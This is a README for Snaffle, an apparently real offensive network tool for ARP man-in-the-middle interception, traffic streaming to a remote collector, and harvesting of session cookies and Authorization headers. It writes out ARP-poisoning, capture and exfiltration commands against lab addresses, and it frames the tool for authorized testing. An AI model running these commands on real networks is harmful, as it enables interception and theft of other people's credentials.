# Snaffle

**Network interception, distributed packet capture, and session analysis for authorized penetration testing.**

[![Tests](https://github.com/AnouarMohamed/snaffle/actions/workflows/test.yml/badge.svg)](https://github.com/AnouarMohamed/snaffle/actions/workflows/test.yml)
[![Release](https://img.shields.io/github/v/release/AnouarMohamed/snaffle)](https://github.com/AnouarMohamed/snaffle/releases)
[![Go version](https://img.shields.io/badge/Go-1.25-00ADD8?logo=go&logoColor=white)](https://go.dev/)
[![License: MIT](https://img.shields.io/badge/license-MIT-green.svg)](LICENSE)

Snaffle positions an operator as an IPv4 ARP man-in-the-middle, captures raw network frames, streams them to a central collector, reconstructs bounded TCP streams, and exposes protocol metadata and session material visible in the traffic. Captured evidence is stored as standard PCAP files for Wireshark, `tshark`, or `tcpdump`.

**Use only on systems and networks you own or are explicitly authorized to test.**

## Offensive capabilities

| Capability | Implementation |
|---|---|
| **MITM positioning** | Resolves victim and gateway MAC addresses, sends repeated forged ARP replies, and attempts restoration on shutdown or errors. |
| **Live capture and exfiltration** | Captures libpcap frames with BPF filters, writes local PCAPs, and/or streams them to a remote collector over TCP or authenticated TLS. |
| **Session-credential discovery** | Reports HTTP `Cookie`, `Set-Cookie`, and `Authorization` values as replay candidates, alongside credential-like keyword matches. |
| **TCP stream reconstruction** | Reassembles split requests, out-of-order segments, retransmissions, and overlaps with bounded flow state. |
| **TLS reconnaissance** | Extracts SNI and ClientHello/ServerHello session or legacy session IDs from unencrypted, reassembled handshakes. |
| **Protocol inspection** | Reports HTTP requests, headers and printable bodies, plus DNS names over UDP and TCP. |
| **Evidence collection** | Writes one nanosecond-timestamped PCAP per collector session with preserved original wire lengths. |
| **Offline decoding** | `crackxor` performs XOR analysis and known-key AES-ECB/CBC decryption with strict input validation. |

Snaffle does **not** universally decrypt HTTPS, automatically hijack accounts, or guarantee session replay. TLS session IDs are not application cookies. See [Limitations](docs/limitations.md).

## Operational workflow

```text
1. Position       ARP-poison victim and gateway/server
2. Forward        Enable IP forwarding separately
3. Capture        Run snaffle sniff on the interception host
4. Collect        Stream frames into snaffle collect
5. Analyze        Review live events and PCAP evidence
6. Validate       Test credential replay only against authorized applications
```

```bash
# Central collector on the operator machine
./bin/snaffle collect -l 0.0.0.0:4444 -o loot

# Capture and exfiltrate selected traffic
sudo ./bin/snaffle sniff \
  -i eth0 \
  -a 192.168.56.10:4444 \
  -f 'host 192.168.56.20 and host 192.168.56.30'

# Position between a victim and its gateway/server
sudo ./bin/snaffle arp \
  -i eth0 \
  -t 192.168.56.20 \
  -g 192.168.56.30 \
  -p 2s
```

Snaffle intentionally does not change IP forwarding automatically. Stop ARP mode with **Ctrl-C** and verify neighbor-table restoration with `ip neigh`.

## Proof it works

The following screenshot is rendered from a recorded collector/self-test run. It shows session-candidate and HTTP detection; the same run produced a PCAP readable by `tcpdump`.

![Snaffle collector detecting HTTP data and a session cookie](docs/images/collector-selftest.png)

See **[Validation and evidence](docs/VALIDATION.md)** for the full transcript, PCAP output, TLS session-ID tests, and reproduction commands.

## Programs

| Program | Purpose |
|---|---|
| `snaffle sniff` | Capture frames, save local PCAPs, and/or exfiltrate frames to a collector. |
| `snaffle collect` | Receive frames, write PCAPs, reconstruct streams, and emit analysis events. |
| `snaffle arp` | Perform restorable ARP-based MITM positioning between two IPv4 hosts. |
| `snaffle ifaces` | List capture interfaces and addresses. |
| `selftest` | Verify collector protocol, PCAP output, HTTP detection, and session events without root. |
| `crackxor` | Analyze XOR data and decrypt known-key AES-ECB/CBC data. |

## Build

Install Go and libpcap development headers:

```bash
# Fedora
sudo dnf install -y golang libpcap-devel

# Debian/Ubuntu/Kali
sudo apt-get install -y golang libpcap-dev
```

Build all three programs into `bin/`:

```bash
make build
```

Or build directly:

```bash
go build -o snaffle ./cmd/snaffle
go build -o selftest ./cmd/selftest
go build -o crackxor ./cmd/crackxor
```

Live capture and ARP normally require root or suitable packet-capture capabilities. Collector and self-test operation does not.

## Quick verification without root

Start a collector:

```bash
./bin/snaffle collect -l 127.0.0.1:4444 -o loot
```

Send the synthetic test frame from another terminal:

```bash
./bin/selftest -a 127.0.0.1:4444
```

The collector writes a PCAP under `loot/` and reports HTTP, session-cookie, and credential-like events.

## Capture options and transport security

`-f` accepts standard BPF filters. When streaming, Snaffle appends exclusions for collector addresses to reduce capture feedback loops. Existing `-w` files are never overwritten; each capture or reconnect creates a new session file.

Plain TCP is available for simple controlled environments. Optional TLS uses Go's `crypto/tls` with TLS 1.2 or newer:

```bash
# Collector with a server certificate
./bin/snaffle collect -l 192.168.56.10:4444 -o loot \
  -tls-cert server-cert.pem -tls-key server-key.pem

# Sniffer authenticating the collector through a trusted CA
sudo ./bin/snaffle sniff -i eth0 -a collector.lab:4444 \
  -tls-ca lab-ca.pem -tls-server-name collector.lab
```

For mutual TLS, add `-tls-client-ca lab-ca.pem` to the collector and `-tls-cert`/`-tls-key` to the sniffer. `-tls` enables TLS with system trust roots. `-tls-insecure` explicitly disables server verification for disposable environments.

The optional `-k` flag applies repeating-XOR obfuscation to frame payloads. **It is not encryption or authentication** and is not a substitute for TLS.

## Reliability and resource controls

- Versioned, strictly validated messages with sequence and size checks.
- Short read/write handling, heartbeats, deadlines, and graceful shutdown.
- Bounded collector connections and per-session PCAP sizes.
- Per-flow, per-stream, and total per-session inspection buffer limits.
- Flow expiration and deterministic overlap/retransmission handling.
- Nanosecond PCAP timestamps and preserved original wire lengths.
- Collision-resistant, exclusive PCAP creation.
- ARP restoration attempts after cancellation or poisoning failures.

Use `snaffle <command> -h` for all limits and options. Defaults target controlled engagement traffic, not unbounded production capture.

## Container packages

Release `v1.0.0` publishes Linux amd64 images for all three programs:

| Program | Image |
|---|---|
| `snaffle` | `ghcr.io/anouarmohamed/snaffle:v1.0.0` |
| `selftest` | `ghcr.io/anouarmohamed/snaffle-selftest:v1.0.0` |
| `crackxor` | `ghcr.io/anouarmohamed/snaffle-crackxor:v1.0.0` |

Run a collector with host-side output:

```bash
docker run --rm -p 4444:4444 -v "$PWD/loot:/loot" \
  ghcr.io/anouarmohamed/snaffle:v1.0.0 collect -l 0.0.0.0:4444 -o /loot
```

Live capture and ARP inside a container require host-network access and packet capabilities. The VM guide uses native binaries.

## Tests

```bash
go test ./...
go test -race ./...
go vet ./...
make fuzz-smoke
```

The suite covers malformed protocol data, TLS and DNS parsing, split/out-of-order/retransmitted streams, PCAP round trips, collector lifecycle, TLS authentication, session events, XOR/AES vectors, and ARP failures. Benchmarks and fuzz commands are in [Testing](docs/testing.md).

## Documentation

### Operations and validation

- [Validation and evidence](docs/VALIDATION.md) — screenshots, transcripts, and reproduction steps.
- [Session interception labs](docs/SESSION_HIJACKING_LAB.md) — passive HTTPS, HTTP cookie replay, and trusted-CA TLS interception.
- [LAB_GUIDE.md](LAB_GUIDE.md) — isolated Fedora VM topology and cleanup.

### Engineering

- [Architecture](docs/architecture.md)
- [Protocol specification](docs/protocol.md)
- [Testing and benchmarks](docs/testing.md)
- [Limitations](docs/limitations.md)
- [crackxor](docs/crackxor.md)
- [Releases](docs/releasing.md)

## License

MIT. See [LICENSE](LICENSE).
